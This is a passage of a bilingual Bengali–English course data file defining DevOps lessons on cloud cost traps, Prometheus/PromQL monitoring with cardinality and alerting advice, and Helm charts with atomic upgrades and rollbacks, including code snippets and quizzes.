      primer: { title: t("প্রি-ফ্লাইট", "Pre-Flight"), intro: t("৩টি কী-কনসেপ্ট:", "Core concepts:"), terms: [{ term: "Egress", meaning: t("ক্লাউড রিজিয়ন/ইন্টারনেটের বাইরে ডেটা বের হওয়ার খরচ (ইনগ্রেস সাধারণত ফ্রি!)।", "Outbound data transfer fees across AZs, regions, or internet.") }, { term: "VPC Endpoint", meaning: t("পাবলিক ইন্টারনেট বা NAT ছাড়াই প্রাইভেট সার্ভিসে যাওয়ার পথ।", "Private routing path bypassing paid NAT gateways.") }, { term: "Managed Identity", meaning: t("ক্লাউড IAM থেকে পাসওয়ার্ডহীন স্বয়ংক্রিয় টোকেন গ্রহণ।", "Passwordless workload identity.") }] },
      naiveExample: { heading: t("ভুল: ক্রস-রিজিয়ন DB ও বাজেট অ্যালার্টহীন অ্যাকাউন্ট", "Naive: Cross-Region Chatty DB & Zero Spend Alerts"), intro: t("দুটিই ক্লাউড শেখার সময় সবচেয়ে দামি ভুল।", "Classic day-one cloud mistakes."), lang: "c", code: `/* BAD: App in us-east-1 querying RDS in ap-southeast-1 (220ms/query!) */`, output: `10 SQL queries = 2.2 seconds latency + huge egress charges!`, whyItFailed: [t("একই রিজিয়নে রাখো ও ডে-ওয়ানে বাজেট অ্যালার্ট দাও।", "Co-locate dependencies and set budget alarms.")] },
      microSteps: [{ stepTitle: t("ধাপ ১: Tagging Strategy", "Step 1: Tag Every Resource"), explain: t("সব রিসোর্সে `env`, `team`, `service` ট্যাগ দিলে মাস শেষে ঠিক কোন ফিচার কত খরচ করছে সাথে সাথে বোঝা যায়।", "Clean tagging unlocks FinOps visibility."), lang: "c", code: `/* tags: { env: "prod", team: "payments", service: "orders-api" } */`, output: `Per-service cost breakdown unlocked`, breakdown: [t("ট্যাগিং ছাড়া ক্লাউড কস্ট কমানো অন্ধকারে তির ছোঁড়ার মতো।", "You cannot optimize what you cannot attribute.")] }],
      traps: [
        { title: t("Trap 1: S3/Blob Traffic Through NAT", "Surprise NAT Bill"), severity: "perf", lang: "c", incorrectCode: `/* Private subnet -> NAT Gateway -> S3 (10 TB/day) */`, errorOutput: `$1,000+/month wasted on same-region NAT fees!`, correctCode: `/* Attach free S3 Gateway VPC Endpoint / Azure Private Endpoint */`, explanation: t("ফ্রি এন্ডপয়েন্ট দিয়ে প্রাইভেট ব্যাকবোন ব্যবহার করো।", "Bypass NAT for intra-region storage.") },
        { title: t("Trap 2: Orphaned Disks & Idle Load Balancers", "Silent Zombie Spend"), severity: "perf", lang: "c", incorrectCode: `/* Terminating VM while leaving unattached 1TB EBS + unused ALB */`, errorOutput: `Pays hundreds/month for completely unused resources!`, correctCode: `/* Manage resources via Terraform/Bicep + weekly orphan audit */`, explanation: t("IaC ও ট্যাগিং দিয়ে অরফান রিসোর্স শূন্যে রাখো।", "Automate cleanup with IaC lifecycle rules.") },
        { title: t("Trap 3: No Cloud Budget Alarms", "Runaway Cost Incident"), severity: "crash", lang: "c", incorrectCode: `/* Zero billing alerts configured on new prod account */`, errorOutput: `Discovers $18,000 runaway loop 29 days later!`, correctCode: `/* Set 50%/80%/100% Budget alerts + anomaly notifications */`, explanation: t("ডে-ওয়ান অ্যালার্ট দিয়ে ক্ষতি কয়েক ডলারে সীমাবদ্ধ রাখো।", "Alert early on abnormal spend spikes.") },
      ],
      advancedDive: { heading: t("Mid → Staff+ Probes", "Mid → Staff+ Probes"), intro: t("আরও গভীরে:", "Follow-ups:"), blocks: [{ title: t("Mid → Staff Probe", "Mid → Staff Probe"), body: t("**Mid:** `PaaS` বনাম `IaaS` বনাম `Serverless`? **Senior:** ক্রস-AZ ডেটা ট্রান্সফার ফি ($0.01/GB each way) হাই-থ্রুপুট Kafka ক্লাস্টারে কীভাবে বিল ৩× বাড়ায়? **Staff+:** ‘Multi-Cloud’ আসলেই কখন লাভজনক বনাম কখন কেবল সবচেয়ে কম সাধারণ হর (lowest common denominator) ও ডাবল অপস খরচ?", "**Staff+:** Treat active multi-cloud strictly as a regulatory/resilience mandate — single-cloud well-architected wins for most orgs.") }], checklist: [t("বাজেট অ্যালার্ট ও ট্যাগিং।", "Budgets & tags enabled."), t("VPC Endpoint + রিজিয়ন কো-লোকেশন।", "No wasteful NAT/egress.")] },
      practicePrompt: { title: t("মিনি চ্যালেঞ্জ: Sketch a 3-Tier Cloud Architecture", "Mini Challenge: Map Both Clouds"), prompt: t("একটি API + Worker + Postgres + Secrets অ্যাপ AWS ও Azure দুই ক্লাউডেই সমতুল্য সার্ভিস দিয়ে ১ টেবিলে ম্যাপ করো।", "Create a clean 5-row AWS ↔ Azure service map for your app."), hint: t("Compute, DB, Queue, Storage, Secrets — এই ৫টি রো দাও।", "Keep it concise and cost-aware."), lang: "c", sampleSolution: `// ContainerApps/Fargate | PG Flex/RDS | ServiceBus/SQS | Blob/S3 | KeyVault/SecretsMgr`, variationTwists: [{ title: t("Add Budget", "Cost Guardrail"), prompt: t("প্রতিরোধমূলক ৩টি কস্ট ট্যাগ ও অ্যালার্ট থ্রেশহোল্ড লেখো।", "Define team/env/service tags.") }, { title: t("Egress Audit", "Spot Paid Hops"), prompt: t("কোথায় VPC Endpoint বসবে চিহ্নিত করো।", "Eliminate NAT paths.") }] },
      nextBridge: { text: t("এবার দেখো প্রোডাকশনে কী ঘটছে তা রিয়েল-টাইমে মাপার মূল অস্ত্র: **Prometheus & Grafana (PromQL + Burn-Rate Alerts)**!", "Next: Prometheus & Grafana monitoring — PromQL `rate()`, histogram quantiles, cardinality traps & actionable alerts!"), nextSlug: "devops-prometheus-grafana-alerting", nextTitle: t("Prometheus & Grafana", "Prometheus & Grafana") },
    },
  },

  // 3. Monitoring: Prometheus & Grafana
  {
    slug: "devops-prometheus-grafana-alerting",
    stageId: 10,
    order: 1012,
    codeMode: "tri-lang",
    title: t(
      "মনিটরিং: Prometheus, PromQL ও Grafana (Golden Signals, Cardinality Trap ও Alerting)",
      "Monitoring: Prometheus, PromQL & Grafana (Golden Signals & Alerting)",
    ),
    shortTitle: t("Prometheus & Grafana", "Prometheus & Grafana"),
    summary: t(
      "**Counter বনাম Gauge বনাম Histogram**, আসল **PromQL (`rate()`, `histogram_quantile()`)**, **High-Cardinality `user_id` OOM ট্র্যাপ**, Grafana ড্যাশবোর্ড ও **Alert Fatigue-মুক্ত Burn-Rate অ্যালার্ট**!",
      "Master Prometheus metric types, PromQL `rate()` and P99 `histogram_quantile()`, avoiding high-cardinality OOM explosions, Grafana dashboards, and symptom-based alerting.",
    ),
    readMinutes: 22,
    difficulty: "Intermediate",
    prerequisites: ["devops-aws-azure-core-services"],
    whyItMatters: t(
      "লগ দিয়ে *কেন* ভাঙল জানা যায়; **মেট্রিক্স (Prometheus + Grafana)** দিয়ে *কখন, কত শতাংশ, আর P99 কত* তা ১ সেকেন্ডে দেখা যায়! আর একটি ভুল `user_id` লেবেল পুরো Prometheus সার্ভারকে OOM-Kill করে দিতে পারে!",
      "Prometheus and Grafana answer 'is it broken right now and how fast is P99?' — yet misusing raw counters or high-cardinality labels silently breaks alerting or OOMs the cluster.",
    ),
    mentalModel: {
      heading: t("Counter / Gauge / Histogram → PromQL → Actionable Alert", "Pick Metric Type, Rate Correctly, Alert on Symptoms"),
      paragraphs: [
        t(
          "**৩টি মূল মেট্রিক টাইপ:** **Counter** (কেবল বাড়ে: মোট রিকোয়েস্ট, এরর — সবসময় **`rate()`** দিয়ে পড়ো!), **Gauge** (ওঠে-নামে: CPU, RAM, active connections), **Histogram** (বাকেটে ল্যাটেন্সি: **`histogram_quantile(0.99, sum by (le) (rate(...)))`** দিয়ে P99!)।",
          "**Metric Types:** Counters only go up (wrap in `rate()`!); Gauges rise/fall (RAM, queue depth); Histograms bucket latency so you can accurately compute P95/P99 across pods!",
        ),
        t(
          "**High-Cardinality Trap (Prometheus OOM!):** মেট্রিক লেবেলে কেবল **সীমিত সেটের মান** (`method`, `route`, `status_code`) রাখো! কখনোই **`user_id`, `order_id`, `email` বা কাঁচা `/orders/12345` URL** নয় — প্রতি ইউনিক মানে নতুন time-series তৈরি হয়ে RAM শেষ!",
          "**Cardinality Rule:** Keep labels strictly bounded (`route`, `status`). High-cardinality IDs (`user_id`, raw URLs) belong strictly in traces/logs, never Prometheus labels!",
        ),
        t(
          "**Symptom Alerting (Alert Fatigue মুক্ত!):** ‘CPU 75%’ হলেই রাত ৩টায় ঘুম ভাঙাবে না! অ্যালার্ট করো **ইউজারের কষ্টের ওপর** — যেমন `5xx Error Rate > 2%` অথবা **SLO Burn-Rate**!",
          "**Alert on Symptoms:** Page humans on user-visible symptoms (error rate, P99 SLO burn), not noisy transient CPU spikes!",
        ),
      ],
      analogy: t(
        "গাড়ির **মোট কিলোমিটার** হলো Counter (`rate()` = গতি km/h!), **তেলের ট্যাংক** হলো Gauge, আর **ড্যাশবোর্ডের স্পিডোমিটারে অ্যালার্ট** হলো Grafana — কেবল ইঞ্জিন আসলেই বিপদে পড়লে সাইরেন বাজাবে!",
        "Odometer = Counter (take `rate()` for speed!), fuel tank = Gauge, and latency buckets = Histogram for accurate P99!",
      ),
    },
    predictPuzzle: {
      prompt: t(
        "একটি টিম প্রতিটি পডের গড় ল্যাটেন্সির `avg(p99_gauge)` নিয়ে পুরো সার্ভিসের **সঠিক P99** বের করার চেষ্টা করল। এটি কি সঠিক P99 নাকি **গাণিতিকভাবে ভুল**?",
        "A dashboard computes cluster-wide P99 by averaging each pod's precomputed P99 gauge: `avg(pod_p99_ms)`. Is that valid?",
      ),
      answer: t(
        "**গাণিতিকভাবে সম্পূর্ণ ভুল (‘average of percentiles’!)** ১টি পড ১,০০০ রিকোয়েস্ট আর অন্য পড ১০টি রিকোয়েস্ট পেলেও `avg()` সমান ওয়েট দেয়! সঠিক উপায়: **Histogram বাকেট** যোগ করে **`histogram_quantile(0.99, sum by (le) (rate(http_duration_bucket[5m])))`**!",
        "**Never average percentiles!** You cannot mathematically average P99 values across unevenly loaded pods. Aggregate raw **Histogram buckets** first, then call `histogram_quantile(0.99, ...)`!",
      ),
    },
    visualizerId: "big-o",
    visualizerIntro: t(
      "হাই-কার্ডিনালিটি লেবেল সংখ্যা বাড়লে Prometheus মেমোরি ও সিরিজ সংখ্যা কীভাবে বিস্ফোরিত হয় কল্পনা করো।",
      "Visualize how multiplicative label cardinality (`users × routes × status`) explodes memory.",
    ),
    codeExample: {
      title: t("Core PromQL Queries & Safe Bounded Labels — C / Rust / C#", "Prometheus PromQL & Label Hygiene — C / Rust / C#"),
      description: t("সঠিক `rate()`, `histogram_quantile()` এবং নিরাপদ লো-কার্ডিনালিটি রুট টেমপ্লেট।", "Production PromQL queries and normalized route labeling."),
      c: {
        code: `/* Essential PromQL queries:
 * Error ratio (%):
 *   sum(rate(http_requests_total{status=~"5.."}[5m]))
 *     / sum(rate(http_requests_total[5m]))
 * Cluster P99 latency (seconds):
 *   histogram_quantile(0.99,
 *     sum by (le) (rate(http_request_duration_seconds_bucket[5m]))) */
#include <stdio.h>
int main(void) { puts("Use route template /orders/:id, never /orders/98231!"); return 0; }`,
        note: t("সবসময় `sum by (le)` দিয়ে পডগুলোর বাকেট আগে যোগ করে তারপর `histogram_quantile` চালাও!", "Always `rate()` then `sum by (le)` *before* `histogram_quantile()`."),
        runCmd: "gcc prom_note.c -o prom_note && ./prom_note",
      },
      rust: {
        code: `fn normalize_route(path: &str) -> &'static str {
    if path.starts_with("/orders/") { "/orders/:id" } else { "/other" }
}
fn main() { println!("{}", normalize_route("/orders/987654")); }`,
        note: t("ডাইনামিক ID টেমপ্লেটে বদলে না নিলে Prometheus-এ কার্ডিনালিটি বিস্ফোরণ ঘটে।", "Normalize dynamic path IDs before recording metric labels."),
        runCmd: "rustc prom_note.rs && ./prom_note",
      },
      csharp: {
        code: `// Use route template metadata ("/orders/{id}"), never Request.Path ("/orders/42")!
string routeTemplate = "/orders/{id}";
Console.WriteLine($"safe label: route={routeTemplate}");`,
        note: t("ASP.NET Core OpenTelemetry বিল্ট-ইনভাবে `http.route` টেমপ্লেট ব্যবহার করে।", "Always record route templates, never raw URLs."),
        runCmd: "dotnet run",
      },
    },
    keyTakeaways: [
      { title: t("Counter → সর্বদা `rate()`", "Never Plot Raw Counters"), detail: t("পড রিস্টার্টে কাউন্টার `0`-তে নামলেও `rate()` সঠিকভাবে রিসেট হ্যান্ডেল করে।", "`rate()` handles counter resets automatically.") },
      { title: t("No `user_id` / Raw URL Labels", "Protect Cardinality"), detail: t("ইউনিক আইডি সবসময় **Traces / Logs**-এ, মেট্রিক্সে কেবল সীমিত ট্যাগ!", "Keeps Prometheus fast and prevents OOM kills.") },
      { title: t("Histograms > Avg Percentiles", "True Cluster P99"), detail: t("`histogram_quantile(0.99, sum by (le) (rate(...)))`ই একমাত্র নির্ভুল P99।", "Never average precomputed percentiles across pods.") },
    ],
    tradeoffColumns: ["Metric Type", "Valid PromQL", "Invalid Mistake"],
    tradeoffs: [
      { label: t("Counter", "Counter"), c: t("rate(m[5m]) / increase()", "Rate"), rust: t("Plotting raw monotonic line", "Meaningless"), csharp: t("Requests & errors", "Cumulative") },
      { label: t("Histogram", "Histogram"), c: t("histogram_quantile(0.99, sum by (le))", "Exact P99"), rust: t("avg(pod_p99_gauge)", "Math error"), csharp: t("Latency SLOs", "Aggregatable") },
    ],
    quiz: [
      { id: "dev-pr-q1", question: t("Prometheus-এ `http_requests_total` মেট্রিকে `label=\"user_id\"` যোগ করার ২০ মিনিট পরই এটি **OOM-Kill** হলো কেন?", "Adding `user_id` as a Prometheus label caused an OOM kill because:"), options: [t("প্রতিটি ইউনিক `user_id` আলাদা Time-Series তৈরি করেছে (**High Cardinality Explosion**!)", "Every unique `user_id` spawns a separate time series (**cardinality explosion**)!"), t("Prometheus সংখ্যা সাপোর্ট করে না", "No ints"), t("Grafana ভুল রং দিয়েছে", "UI bug")], correctIndex: 0, explanation: t("হাই-কার্ডিনালিটি ID কেবল লগ ও ডিস্ট্রিবিউটেড ট্রেস স্প্যানে দাও।", "Keep metric labels low-cardinality.") },
      { id: "dev-pr-q2", question: t("১০টি পডের প্রতিটির P99 আলাদা বের করে `avg(pod_p99)` নিলে সমস্যা কী?", "Why is `avg(pod_p99)` across 10 pods mathematically incorrect?"), options: [t("পার্সেন্টাইল কখনোই গড় করা যায় না — **Histogram বাকেট** `sum by (le)` করে `histogram_quantile` লাগে!", "Percentiles aren't additive/averageable — aggregate raw histogram buckets first!"), t("P99 সবসময় ০ হয়", "Always 0"), t("এটি একদম সঠিক সূত্র", "Valid math")], correctIndex: 0, explanation: t("ভারসাম্যহীন ট্রাফিকে গড় P99 বাস্তব ইউজার অভিজ্ঞতা লুকিয়ে রাখে।", "Always compute quantiles over aggregated histograms.") },
      { id: "dev-pr-q3", question: t("`http_requests_total` কাউন্টার পড রিস্টার্টের পর `50,000 → 10` এ নেমে গেল! `rate(...[5m])` কী করবে?", "After a pod restarts resetting a counter from `50,000` to `10`, how does `rate([5m])` behave?"), options: [t("রিসেটটি নিজেই শনাক্ত করে **সঠিক ধনাত্মক হার** হিসাব করে!", "Automatically detects the counter reset and computes the correct positive rate!"), t("নেগেটিভ সংখ্যা রিটার্ন করে", "Returns negative"), t("ক্র্যাশ করে", "Crashes")], correctIndex: 0, explanation: t("এ জন্যই কাউন্টারে কখনো কাঁচা বিয়োগ নয়, `rate()`/`irate()` ব্যবহার করো।", "`rate()` handles counter resets cleanly.") },
      { id: "dev-pr-q4", question: t("রাত ৩টায় **Alert Fatigue** ঠেকাতে কোন অ্যালার্টটি পেজ করা সবচেয়ে যৌক্তিক?", "Which alert should page an on-call engineer at 3 AM?"), options: [t("**৫xx এরর হার / SLO Burn-Rate** (ইউজারের আসল কষ্ট হচ্ছে!)", "**User-visible 5xx rate / SLO burn-rate**!"), t("একটি পডে ১০ সেকেন্ডের জন্য CPU 72%", "10s CPU 72% blip"), t("ডিস্কে ৪০% জায়গা ফাঁকা", "40% disk used")], correctIndex: 0, explanation: t("লক্ষণভিত্তিক (symptom-based) অ্যালার্ট সিগন্যাল-টু-নয়েজ অনেক বাড়ায়।", "Page on symptoms, dashboard on causes.") },
      { id: "dev-pr-q5", question: t("Prometheus **`rate(m[5m])`**-এর ভেতর `[5m]` উইন্ডোটি কমপক্ষে কেমন হওয়া উচিত?", "Minimum safe range-window length inside Prometheus `rate(m[window])`?"), options: [t("কমপক্ষে **`4 × scrape_interval`** (যেমন `15s` স্ক্র্যাপে `1m+` / `5m`)!", "At least **`4 × scrape_interval`** (e.g. `1m+` or `5m` for `15s` scrapes)!"), t("`1s` (স্ক্র্যাপ ইন্টারভালের চেয়ে ছোট!)", "Smaller than scrape"), t("সর্বদা `0s`", "Zero")], correctIndex: 0, explanation: t("উইন্ডো ছোট হলে কম স্যাম্পলের কারণে গ্রাফে ফাঁকা জায়গা (`no data`) আসে।", "Need at least 2–4 samples inside the window.") },
    ],
    furtherReading: [REF_PROM_QUERY],
    deepChapter: {
      primer: { title: t("প্রি-ফ্লাইট", "Pre-Flight"), intro: t("৩টি কী-কনসেপ্ট:", "Core concepts:"), terms: [{ term: "Cardinality", meaning: t("একটি মেট্রিকের ইউনিক লেবেল কম্বিনেশনের মোট সংখ্যা।", "Total unique label combinations generating distinct time series.") }, { term: "Golden Signals", meaning: t("Latency, Traffic, Errors, ও Saturation — SRE-এর ৪ মূল মাপকাঠি।", "Google SRE's four essential service signals.") }, { term: "Burn Rate", meaning: t("কত দ্রুত তোমার মাসিক SLO এরর বাজেট শেষ হয়ে যাচ্ছে।", "Speed at which error budget is being consumed.") }] },
      naiveExample: { heading: t("ভুল: কাঁচা `Request.Path` লেবেল ও `avg(p99)`", "Naive: Raw URL Labels & Averaged Percentiles"), intro: t("বট স্ক্যানার ১০,০০০ র‍্যান্ডম `/404-xyz` হিট করলেই Prometheus ক্র্যাশ!", "Unbounded raw URLs turn harmless 404 scans into Prometheus OOMs."), lang: "c", code: `/* BAD label: path="/users/8f12c4/orders/9921" (millions of series!) */`, output: `Prometheus RAM explodes -> monitoring blind during outage!`, whyItFailed: [t("রুট টেমপ্লেট (`/users/:id/orders/:oid`) ও Histogram বাকেট ব্যবহার করো।", "Normalize labels and aggregate raw buckets.")] },
      microSteps: [{ stepTitle: t("ধাপ ১: 4-Panel Grafana Service View", "Step 1: One Clean Golden-Signals Row"), explain: t("প্রতিটি সার্ভিসের জন্য মাত্র ৪টি প্যানেল শুরুতে যথেষ্ট: **RPS**, **Error %**, **P50/P95/P99**, ও **CPU/RAM**।", "Build clarity before cluttering dashboards with 50 graphs."), lang: "c", code: `/* Panel 1: Traffic | Panel 2: Errors | Panel 3: P99 | Panel 4: Saturation */`, output: `Instant triage clarity during incidents`, breakdown: [t("প্রতিটি প্যানেলে ডেপ্লয়মেন্ট ভার্সন অ্যানোটেশন রাখো।", "Annotate deploy markers to correlate spikes immediately.")] }],
      traps: [
        { title: t("Trap 1: Raw URL or `user_id` Label", "Cardinality OOM"), severity: "crash", lang: "rust", incorrectCode: `// counter.inc(&[("url", raw_request_path), ("user", user_id)])`, errorOutput: `Prometheus exceeds memory limit and drops all alerting!`, correctCode: `// counter.inc(&[("route", "/orders/:id"), ("status", "5xx")])`, explanation: t("লেবেল মানের সেট সবসময় ছোট রাখো।", "Bound label cardinality tightly.") },
        { title: t("Trap 2: Averaging P99 Gauges", "Misleading Dashboard"), severity: "perf", lang: "c", incorrectCode: `/* avg(http_latency_p99_seconds) */`, errorOutput: `Hides real P99 spikes on hot pods!`, correctCode: `/* histogram_quantile(0.99, sum by (le) (rate(http_latency_bucket[5m]))) */`, explanation: t("বাকেট যোগ করে তারপর কোয়ান্টাইল নাও।", "Never average percentiles.") },
        { title: t("Trap 3: Alerting on Transient CPU", "Alert Fatigue"), severity: "perf", lang: "c", incorrectCode: `/* expr: node_cpu_seconds > 0.70  for: 10s */`, errorOutput: `On-call ignores real outage pages due to 50 false alarms/week!`, correctCode: `/* Page strictly on multi-window error burn-rate or sustained outage */`, explanation: t("ইউজারের দৃশ্যমান সমস্যায় পেজ করো।", "Alert on symptoms, not transient causes.") },
      ],
      advancedDive: { heading: t("Mid → Staff+ Probes", "Mid → Staff+ Probes"), intro: t("আরও গভীরে:", "Follow-ups:"), blocks: [{ title: t("Mid → Staff Probe", "Mid → Staff Probe"), body: t("**Mid:** `Counter` বনাম `Gauge`? **Senior:** Prometheus **Native Histograms** (sparse exponential buckets) কেন ক্লাসিক ফিক্সড বাকেটের চেয়ে কম কার্ডিনালিটি ও বেশি নির্ভুল? **Staff+:** Multi-window, multi-burn-rate অ্যালার্টিং (`2% budget in 1h` + `5% in 6h`) কীভাবে ফাস্ট-বার্ন ও স্লো-বার্ন দুটোই ধরে?", "**Staff+:** Dual-window burn-rate alerts detect both sudden outages and slow leaks with minimal false positives.") }], checklist: [t("কোনো `user_id`/raw URL লেবেল নেই।", "Bounded metric cardinality."), t("`rate()` + `histogram_quantile()` সঠিক।", "Accurate PromQL expressions.")] },
      practicePrompt: { title: t("মিনি চ্যালেঞ্জ: Write 3 PromQL Queries", "Mini Challenge: Golden Signals PromQL"), prompt: t("একটি API-র জন্য RPS, `5xx` এরর হার %, ও ক্লাস্টার P99 ল্যাটেন্সি বের করার ৩টি PromQL কোয়েরি লেখো।", "Author the 3 core Golden Signals PromQL queries from memory."), hint: t("`histogram_quantile`-এর ভেতর **`sum by (le)`** ভুলো না!", "Keep the `le` label when summing histogram buckets."), lang: "c", sampleSolution: `// sum(rate(req_total[5m])) | 5xx/total | histogram_quantile(0.99, sum by (le) (rate(dur_bucket[5m])))`, variationTwists: [{ title: t("Per-Route P99", "Group by Route"), prompt: t("`sum by (le, route)` দিয়ে প্রতিটি রাউটের আলাদা P99 বের করো।", "Preserve `route` alongside `le`.") }, { title: t("SLO Alert", "1h Burn Rule"), prompt: t("`5xx ratio > 0.02 for 5m` অ্যালার্ট রুল স্কেচ করো।", "Add `for: 5m` to suppress single-scrape noise.") }] },
      nextBridge: { text: t("Wave A-র শেষ লেসনে যাও: **Helm (Charts, Values, Templates, `--atomic` Upgrade ও Instant Rollback)**!", "Final Wave A lesson: Helm — Kubernetes packaging, values overrides, safe `--atomic` upgrades & instant rollbacks!"), nextSlug: "devops-helm-charts-rollbacks", nextTitle: t("Helm Charts & Rollbacks", "Helm Charts & Rollbacks") },
    },
  },

  // 4. Helm
  {
    slug: "devops-helm-charts-rollbacks",
    stageId: 10,
    order: 1013,
    codeMode: "tri-lang",
    title: t(
      "Helm: Charts, Values, Go Templates, `helm template` ডিবাগ, `--atomic` Upgrade ও Rollback",
      "Helm: Charts, Values, Templates, `--atomic` Upgrades & Rollbacks",
    ),
    shortTitle: t("Helm Charts & Rollbacks", "Helm Charts & Rollbacks"),
    summary: t(
      "Kubernetes YAML কপি-পেস্ট নয় — **Helm Chart** দিয়ে `dev`/`staging`/`prod` টেমপ্লেটিং, **`helm template` / `--dry-run`**, সিক্রেট-মুক্ত `values.yaml`, **`--atomic` অটো-রোলব্যাক** ও রিলিজ হিস্টোরি!",
      "Package Kubernetes apps cleanly with Helm: reusable charts, environment values files, safe `helm template`/diff previews, secret hygiene, `--atomic` auto-rollbacks, and `helm rollback`.",
    ),
    readMinutes: 19,
    difficulty: "Intermediate",
    prerequisites: ["devops-kubernetes-pods-gateway-pss", "devops-prometheus-grafana-alerting"],
    whyItMatters: t(
      "`kubectl apply`-তে একই Deployment YAML ৩টি এনভায়রনমেন্টে কপি-পেস্ট করলে কনফিগ ড্রিফট অবধারিত! **Helm** প্যারামিটারাইজড প্যাকেজ ও ১-কমান্ড **`helm rollback`** দিয়ে ডিপ্লয়মেন্টকে নিরাপদ ও পুনর্ব্যবহারযোগ্য করে।",
      "Helm eliminates duplicated K8s YAML across environments and turns broken upgrades into one-command or automatic `--atomic` rollbacks.",
    ),
    mentalModel: {
      heading: t("Chart (ব্লুপ্রিন্ট) + Values (এনভায়রনমেন্ট) = Release (লাইভ K8s)", "Chart + Values = Versioned Release"),
      paragraphs: [
        t(
          "**`Chart.yaml` + `templates/` + `values.yaml`:** **`templates/`** হলো Go-template YAML ব্লুপ্রিন্ট, আর **`values-prod.yaml`** হলো শুধু ওই এনভায়রনমেন্টের সংখ্যা/ট্যাগ (`replicaCount`, `image.tag`)!",
          "**Core Anatomy:** Templates define parameterized K8s manifests; environment-specific values files supply safe overrides without duplicating YAML.",
        ),
        t(
          "**`helm upgrade --install --atomic --timeout 5m`:** `--atomic` দিলে কোনো পড রেডি হতে ব্যর্থ হলে Helm নিজে থেকেই **আগের সুস্থ ভার্সনে রোলব্যাক** করে নেয়!",
          "**Atomic Upgrades:** Adding `--atomic` tells Helm to automatically revert to the prior working revision if readiness checks fail before `--timeout`.",
        ),
        t(
          "**সিক্রেট সতর্কতা:** `values-prod.yaml`-এ **কখনোই প্লেইনটেক্সট পাসওয়ার্ড** রেখে গিটে কমিট করবে না! **External Secrets Operator / Azure Key Vault / Vault** দিয়ে রানটাইমে ইনজেক্ট করো।",
          "**Never Commit Secrets in `values.yaml`:** Values files live in Git and release Secrets in cluster etcd — inject real secrets externally via Vault / ESO / Cloud KMS.",
        ),
      ],
      analogy: t(
        "Helm Chart হলো **বাড়ির ছাঁচ**, `values-prod.yaml` হলো **কোন রঙ ও কয় তলা তার অর্ডার**, আর `--atomic` হলো **বিল্ডিং পরীক্ষায় ফেল করলে সাথে সাথে আগের নকশায় ফিরে যাওয়া!**",
        "Chart = reusable blueprint; values = environment order sheet; `--atomic` = automatic revert if health checks fail.",
      ),
    },
    predictPuzzle: {
      prompt: t(
        "কেউ একজন **`helm rollback my-app 1`** চালাল। এটি কি রিলিজ নম্বর কমিয়ে আবার `1` করে দেয়, নাকি **`REVISION 4`** বানিয়ে পুরোনো কনফিগ দিয়ে আপডেট করে — আর **ডাটাবেস মাইগ্রেশন** কি অটো-রোলব্যাক হয়?",
        "Running `helm rollback my-app 1` creates what revision, and does it automatically undo **database schema migrations**?",
      ),
      answer: t(
        "**১) একটি নতুন `REVISION` (যেমন `4`) তৈরি করে পুরোনো ম্যানিফেস্ট রি-অ্যাপ্লাই করে!** **২) না — Helm কেবল K8s রিসোর্স রোলব্যাক করে, DB স্কিমা বা ডেটা কখনোই রোলব্যাক করে না!** তাই সবসময় **Backward-Compatible Expand-Contract** মাইগ্রেশন রাখো!",
        "**Creates a new revision** restoring the old manifests — and **NEVER reverts database schema changes!** Always design backward-compatible expand-contract migrations!",
      ),
    },
    visualizerId: "k8s-rollout-probes",
    visualizerIntro: t(
      "রিলিজ আপগ্রেড ফেইল করলে রেডিনেস প্রোব কীভাবে `--atomic` রোলব্যাক ট্রিগার করে দেখে নাও।",
      "Readiness probes drive Helm's `--wait` and `--atomic` auto-rollback decisions.",
    ),
    codeExample: {
      title: t("Essential Safe Helm Commands — C / Rust / C#", "Safe Helm Lifecycle Commands — C / Rust / C#"),
      description: t("রেন্ডার, ডিফ, অ্যাটমিক আপগ্রেড ও রোলব্যাকের প্রতিদিনের CLI ফ্লো।", "Daily production workflow: lint → template → diff → atomic upgrade."),
      c: {
        code: `/* Safe Helm release workflow:
 * 1) helm lint ./chart
 * 2) helm template my-app ./chart -f values-prod.yaml
 * 3) helm upgrade --install my-app ./chart -f values-prod.yaml --atomic --timeout 5m
 * 4) helm history my-app
 * 5) helm rollback my-app 2 */
#include <stdio.h>
int main(void) { puts("Always run helm lint + template before upgrade --atomic!"); return 0; }`,
        note: t("প্রোডাকশনে `helm diff upgrade` প্লাগইন দিলে ঠিক কোন YAML লাইন বদলাচ্ছে আগেই দেখা যায়!", "Pair with `helm-diff` to preview exact cluster changes before applying."),
        runCmd: "gcc helm_note.c -o helm_note && ./helm_note",
      },
      rust: {
        code: `fn main() {
    println!("helm upgrade --install api ./chart --set image.tag=sha-abc123 --atomic");
}`,
        note: t("ইমেজ ট্যাগ সবসময় `:sha` পিন করো, কখনো `:latest` নয়!", "Always pass immutable SHA tags to Helm."),
        runCmd: "rustc helm_note.rs && ./helm_note",
      },
      csharp: {
        code: `Console.WriteLine("Note: helm rollback restores K8s YAML ONLY — NOT DB migrations!");`,
        note: t("মাইগ্রেশনকে সবসময় ব্যাকওয়ার্ড-কম্প্যাটিবল (Expand-Contract) রাখো।", "Never couple destructive DB drops to app chart upgrades."),
        runCmd: "dotnet run",
      },
    },
    keyTakeaways: [
      { title: t("`helm lint` + `template` আগে", "Render Before Applying"), detail: t("ইন্ডেন্টেশন ও ভুল ভ্যালু ক্লাস্টারে পৌঁছানোর আগেই ধরে ফেলো।", "Validate generated YAML locally in CI.") },
      { title: t("`--atomic --timeout 5m`", "Self-Healing Deploys"), detail: t("নতুন পড রেডি না হলে স্বয়ংক্রিয়ভাবে আগের সুস্থ রিভিশনে ফিরে যায়।", "Prevents leaving broken half-rolled releases.") },
      { title: t("Helm ≠ DB Rollback", "Expand-Contract DB"), detail: t("`helm rollback` কেবল K8s অবজেক্ট ফেরত আনে — DB স্কিমা নয়!", "Keep schema changes backward-compatible across revisions.") },
    ],
    tradeoffColumns: ["Option", "Strength", "Watchout"],
    tradeoffs: [
      { label: t("Helm Charts", "Helm"), c: t("Versioned packages + rollbacks", "Packaging"), rust: t("Go-template complexity", "Indent bugs"), csharp: t("Third-party & multi-env apps", "CNCF standard") },
      { label: t("Kustomize", "Kustomize"), c: t("Plain YAML overlays, no templates", "Patching"), rust: t("Weaker release packaging", "No history"), csharp: t("Simple internal apps", "GitOps friendly") },
    ],
    quiz: [
